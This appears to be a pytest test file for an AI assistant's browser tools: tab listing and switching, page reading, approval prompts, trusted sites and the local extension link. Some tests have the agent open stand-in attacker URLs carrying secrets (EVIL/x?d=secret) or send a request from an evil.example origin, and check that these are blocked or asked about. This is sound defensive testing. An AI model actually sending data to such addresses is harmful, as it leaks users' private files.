    return windows.Seen(window, area, scale, minimized)


@pytest.fixture
def two_windows(web, monkeypatch):
    """A song and mail in window 7, news and another song in window 9, which is in front."""
    confirm_important(web.settings)
    tab = web.browser.tab
    for number, url, title in [
        (7, "https://video.example.com/a", "First song"), (7, f"https://{MAIL}/", "Test results"),
        (9, f"https://{NEWS}/today", "Today"), (9, "https://video.example.com/b", "Second song"),
        (9, "https://accounts.google.com/signin", "Sign in as Anna"),
    ]:  # fmt: skip
        tab(url, title=title)["window"] = frame(number, 0 if number == 7 else 1920, number == 9)
    for each, active in zip(web.browser.tabs, [True, False, True, False, False], strict=True):
        each["active"] = active
    there = [seen(70, "First song", 0), seen(90, "Today", 1920, scale=1.5)]
    web.front = []
    monkeypatch.setattr(windows, "on_desktop", lambda: there)
    monkeypatch.setattr(windows, "screen", lambda w: "the monitor" if w.handle == 90 else "laptop")
    monkeypatch.setattr(windows, "bring_forward", lambda w: web.front.append(w.handle))
    web.there = there
    return web


async def test_the_list_says_in_which_window_a_tab_is(two_windows):
    listed = (await two_windows.reply().call("list_tabs", {})).text.split("\n")
    assert listed[:7] == [
        "Window 1 (on laptop):",
        "[100] video.example.com: “First song” (shown in its window)",
        f"[101] {MAIL}: title not shown",
        "Window 2 (in front of the others, on the monitor):",
        f"[102] {NEWS}: “Today” (in front)",
        "[103] video.example.com: “Second song”",
        listed[6],
    ]
    assert "show_tab" in listed[6] and "Anna" not in "".join(listed)


async def test_a_tab_is_shown_in_its_own_window(two_windows):
    web, reply = two_windows, two_windows.reply()
    web.there[0] = seen(70, "Test results (3)", 0)  # the title follows the tab
    result = await reply.call("show_tab", {"tab": "[101]"})
    assert result.ok and result.text == f"Tab 101, {MAIL}, is in front of the user now, on laptop."
    assert web.front == [70] and web.browser.tabs[1]["active"]
    assert "Test results" not in result.text
    web.there[1] = seen(90, "Second song", 1920)
    assert "Tab 103" in (await reply.call("show_tab", {"tab": "second song"})).text
    assert "Tab 102" in (await reply.call("show_tab", {"tab": NEWS})).text
    assert web.front == [70, 90, 90] and web.questions == []


async def test_she_is_told_on_which_screen_a_page_is(two_windows):
    web, reply, told = two_windows, two_windows.reply(), []
    emit, reply._emit = reply._emit, lambda event: (told.append(event), emit(event))
    laptop, monitor = web.there[0].area, web.there[1].area
    web.answers += ["allow"] * 3
    assert (await reply.call("read_page", {"tab": "102"})).ok
    assert told[-1]["area"] == monitor and monitor[0] > 1920
    told.clear()
    assert (await reply.call("read_page", {"tab": "103"})).ok  # behind another tab
    assert all("area" not in event for event in told)
    assert (await reply.call("show_tab", {"tab": "100"})).ok
    assert told[-1]["area"] == laptop


async def test_showing_the_wrong_tab_is_not_guessed(two_windows):
    reply = two_windows.reply()
    several = await reply.call("show_tab", {"tab": "video.example.com"})
    assert not several.ok and "[100], [103]" in several.text
    for wanted in ("104", "sign in as anna", "nothing like this", "999", "?!"):
        refused = await reply.call("show_tab", {"tab": wanted})
        assert not refused.ok and "No tab that you can show" in refused.text, wanted
    assert two_windows.front == []


async def test_a_window_that_stays_behind_is_told(two_windows, monkeypatch):
    def refuse(window):
        raise InputRefused("no")

    monkeypatch.setattr(windows, "bring_forward", refuse)
    result = await two_windows.reply().call("show_tab", {"tab": "100"})
    assert "did not bring that window to the front" in result.text
    monkeypatch.setattr(windows, "on_desktop", list)
    result = await two_windows.reply().call("show_tab", {"tab": "100"})
    assert "did not bring that window to the front" in result.text


async def test_look_only_does_not_switch_tabs(two_windows):
    two_windows.settings.tools.level = "look"
    assert not (await two_windows.reply().call("show_tab", {"tab": "100"})).ok


def test_windows_with_the_same_title_are_told_apart():
    def tab(number, left, minimized=False):
        return {"title": "Claude", "window": frame(number, left, minimized=minimized)}

    left, right = seen(1, "Claude", 0), seen(2, "Claude", 1920, scale=1.5)
    away = seen(3, "Claude", -32000, minimized=True)
    found = windows.match([tab(7, 1920), tab(8, 0), tab(9, 0, True)], [away, left, right])
    assert {number: each.window.handle for number, each in found.items()} == {7: 2, 8: 1, 9: 3}
    assert windows.match([tab(7, 0)], [seen(4, "Another page", 500)]) == {}
    assert windows.match([tab(7, 0)], [seen(4, "Another page", 5)])[7].window.handle == 4


def remembering(web):
    async def change(changes):
        web.settings.tools.trusted_sites = changes["tools"]["trusted_sites"]
        return web.settings

    web.service.change_settings = change
    return lambda: web.settings.tools.trusted_sites


async def test_a_yes_for_a_site_is_remembered(web):
    trusted = remembering(web)
    web.browser.tab("https://forum.example.com/a")
    web.answers += ["allow", "allow"]
    assert (await web.reply().call("read_page", {})).ok
    assert "is remembered" in " ".join(web.questions[0]["notes"])
    assert (await web.reply().call("open_page", {"address": NEWS})).ok
    assert trusted() == ["forum.example.com", NEWS]
    later = web.reply()
    assert (await later.call("read_page", {"tab": "forum.example.com"})).ok
    assert (await later.call("open_page", {"address": NEWS})).ok
    assert len(web.questions) == 2
    trusted().clear()  # the user takes it back
    assert not (await web.reply().call("read_page", {"tab": NEWS})).ok


async def test_only_a_plain_yes_for_the_site_is_remembered(web):
    trusted = remembering(web)
    web.answers += ["decline", "allow_reads", "allow", "allow"]
    await web.reply().call("open_page", {"address": "a.example.com"})
    await web.reply().call("open_page", {"address": "b.example.com"})
    for address in ["c.example.com/unsubscribe", "d.example.com/setup.exe"]:
        assert (await web.reply().call("open_page", {"address": address})).ok
        assert "is remembered" not in " ".join(web.questions[-1]["notes"])
    web.has_read_files()
    web.answers += ["allow"]
    assert (await web.reply().call("open_page", {"address": f"{EVIL}/my-secret"})).ok
    assert web.questions[-1]["summary"].startswith("Send an address")
    assert len(web.questions) == 5 and trusted() == []


async def test_a_remembered_site_still_asks_before_an_address_the_model_wrote(web):
    remembering(web)
    web.answers += ["allow"]
    assert (await web.reply().call("open_page", {"address": EVIL})).ok
    web.has_read_files()
    assert not (await web.reply().call("open_page", {"address": f"{EVIL}/x?d=secret"})).ok
    assert web.questions[-1]["summary"].startswith("Send an address")


async def test_a_name_the_model_made_up_is_asked_once(web):
    confirm_important(web.settings)
    trusted = remembering(web)
    web.has_read_files()
    web.answers += ["allow"]
    for _ in range(2):
        assert (await web.reply().call("open_page", {"address": "made-up.example.com"})).ok
    assert len(web.questions) == 1 and trusted() == ["made-up.example.com"]


async def test_whether_a_site_is_open_is_only_told_after_the_approval(web):
    web.answers += ["decline", "allow"]
    assert "declined" in (await web.reply().call("read_page", {"tab": "clinic.example.com"})).text
    allowed = await web.reply().call("read_page", {"tab": "clinic.example.com"})
    assert "not open in any tab" in allowed.text


async def test_long_pages_come_in_parts_and_can_be_searched(web):
    web.answers += ["allow"]
    lines = [f"line {i} " + "x" * 90 for i in range(100)]
    web.browser.pages[f"https://{NEWS}/"] = (lines, [])
    reply = web.reply()
    first = (await reply.call("open_page", {"address": NEWS})).text
    assert "line 0 " in first and "(Part 1 of 4" in first and len(first) < 4000
    tab = web.browser.tabs[0]["id"]
    second = (await reply.call("read_page", {"tab": str(tab), "part": 2})).text
    assert "line 0 " not in second and "line 40 " in second
    found = (await reply.call("read_page", {"tab": str(tab), "contains": "line 77 "})).text
    assert "line 77 " in found and "line 76 " not in found


async def test_the_missing_permission_is_explained(web):
    web.answers += ["allow"]
    web.browser.permitted = False
    result = await web.reply().call("open_page", {"address": NEWS})
    assert not result.ok and "Let it reach all sites" in result.text


async def test_stop_reaches_the_browser_and_ends_at_once(web):
    web.answers += ["allow"]
    web.browser.hang = "open"
    reply = web.reply()
    reply.start("open_page", {"address": NEWS})
    await asyncio.wait_for(web.browser.shows.wait(), 5)
    async with asyncio.timeout(2):
        await reply.close()
        while not web.browser.cancelled:  # noqa: ASYNC110
            await asyncio.sleep(0.01)


async def test_the_tools_are_offered_only_with_a_browser(web):
    assert web.service.offers("open_page", "ChatGPT")
    web.settings.tools.browser = False
    assert not web.service.offers("open_page", "ChatGPT")
    web.settings.tools.browser = True
    web.link.disconnect()
    assert not web.service.offers("open_page", "ChatGPT")
    with pytest.raises(BrowserError):
        await web.link.call("tabs")


# Connection ---------------------------------------------------------------------------------------


async def test_only_who_knows_the_key_is_connected(tmp_path):
    link = BrowserLink(tmp_path / "browser.json")
    await link.start()
    port = json.loads(link.file.read_text("utf-8"))["port"]
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    writer.write(
        b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nOrigin: https://evil.example\r\n" + b"x" * 99
    )
    assert await reader.read() == b""
    writer.close()
    assert not link.available
    with pytest.raises(BrowserError, match="not open"):
        await link.call("tabs")
    await link.stop()
    assert not link.file.exists()


async def test_a_second_browser_does_not_take_over(web):
    second = FakeBrowser()
    with pytest.raises(asyncio.IncompleteReadError):
        await second.connect(web.link.file)
        assert (await asyncio.wait_for(second.task, 5)) is None
    second.writer.close()
    assert (await web.link.call("tabs")) == []


class OldBrowser(FakeBrowser):
    """An extension from before an update, which can load itself again."""

    def __init__(self, link, helps=True):
        super().__init__()
        self.version, self.link, self.helps, self.reloads = "0.2.9", link, helps, 0

    def do_hello(self, **_):
        return super().do_hello() | {"reloads": True}

    def do_reload(self, **_):
        self.reloads += 1
        self.again = asyncio.create_task(self.come_back())
        return True

    async def come_back(self):
        await asyncio.sleep(0.05)
        await self.close()
        if self.helps:
            self.version = extension_version()
        await asyncio.sleep(0.05)
        await self.connect(self.link.file)


@pytest.mark.parametrize("helps", [True, False])
async def test_an_old_extension_is_loaded_again_once(tmp_path, helps):
    link = BrowserLink(tmp_path / "browser.json")
    link.set_up, link.start_browser = True, lambda: False
    await link.start()
    browser = OldBrowser(link, helps)
    await browser.connect(link.file)
    assert await asyncio.wait_for(link.call("tabs"), 5) == []  # a step waits for it
    assert browser.reloads == 1 and not link.outdated
    assert link.state["version"] == (extension_version() if helps else "0.2.9")
    await browser.close()
    await link.stop()


async def test_another_version_that_can_click_is_used_as_it_is(web):
    """Version 0.2.0 cannot load itself again, but does everything that is needed."""
    _, click, _ = await on_page(web, control("Next page"))
    web.link.state["version"] = "0.2.0"
    assert (await click("Next page")).ok and not web.link.outdated


async def test_a_lost_connection_ends_open_steps(web):
    web.browser.hang = "tabs"
    step = asyncio.create_task(web.link.call("tabs"))
    await asyncio.wait_for(web.browser.shows.wait(), 5)
    await web.browser.close()
    with pytest.raises(BrowserError, match="closed during this step"):
        await asyncio.wait_for(step, 5)


async def test_an_older_start_does_not_remove_the_file_of_a_newer_one(tmp_path):
    old, new = (BrowserLink(tmp_path / "browser.json") for _ in range(2))
    await old.start()
    await new.start()
    await old.stop()
    assert new.file.exists()
    await new.stop()
    assert not new.file.exists()


def test_a_test_folder_never_reaches_the_users_browser(tmp_path, monkeypatch):
    monkeypatch.setenv("LOCALAPPDATA", "L:\\")
    monkeypatch.delenv("PAI_DATA_DIR", raising=False)
    assert str(link_file()) == "L:\\PersonalAI\\browser.json"
    assert link_file(tmp_path) == tmp_path / "browser.json"
    monkeypatch.setenv("PAI_DATA_DIR", str(tmp_path))
    assert link_file() == tmp_path / "browser.json"


def test_registration_can_be_undone(tmp_path, monkeypatch):
    values = {}
    monkeypatch.setattr(
        register.winreg, "SetValue", lambda r, key, kind, v: values.update({key: v})
    )
    monkeypatch.setattr(register.winreg, "DeleteKey", lambda root, key: values.pop(key))

    def query(root, key):
        if key not in values:
            raise FileNotFoundError
        return values[key]

    monkeypatch.setattr(register.winreg, "QueryValue", query)
    built = tmp_path / "built.exe"
    monkeypatch.setenv("PAI_RELAY", str(built))
    folder = tmp_path / "browser"
    for content in (b"one", b"two"):
        built.write_bytes(content)
        register.register(folder)
    host = json.loads((folder / "host.json").read_text("utf-8"))
    assert [p.read_bytes() for p in folder.glob("relay-*.exe")] == [b"two"]
    assert host["allowed_origins"] == [f"chrome-extension://{register.extension_id()}/"]
    assert register.is_set_up(folder)
    register.unregister(folder)
    assert values == {} and list(folder.iterdir()) == []
    assert not register.is_set_up(folder)


def test_the_browser_status_and_trusted_sites(client, auth):
    status = client.get("/browser", headers=auth).json()
    assert status["connected"] is False
    saved = client.patch(
        "/settings",
        headers=auth,
        json={"tools": {"trusted_sites": ["https://www.Example.com/x", "example.com"]}},
    )
    assert saved.json()["tools"]["trusted_sites"] == ["example.com"]
    refused = {"tools": {"trusted_sites": ["accounts.google.com"]}}
    assert client.patch("/settings", headers=auth, json=refused).status_code == 422


async def test_a_lost_registration_is_repaired_at_the_start(tmp_path, monkeypatch):
    calls = []
    monkeypatch.setattr(routes, "app_home", lambda: tmp_path)
    monkeypatch.setattr(routes.register, "register", calls.append)
    monkeypatch.setenv("PAI_DATA_DIR", str(tmp_path))  # never the user's browser
    for connected in (False, True):
        if connected:
            (tmp_path / "browser").mkdir()
            (tmp_path / "browser" / "host.json").write_text("{}")
        link = BrowserLink(tmp_path / "browser.json")
        await routes.start_browser_link(link)
        await link.stop()
        assert link.set_up == connected and len(calls) == connected
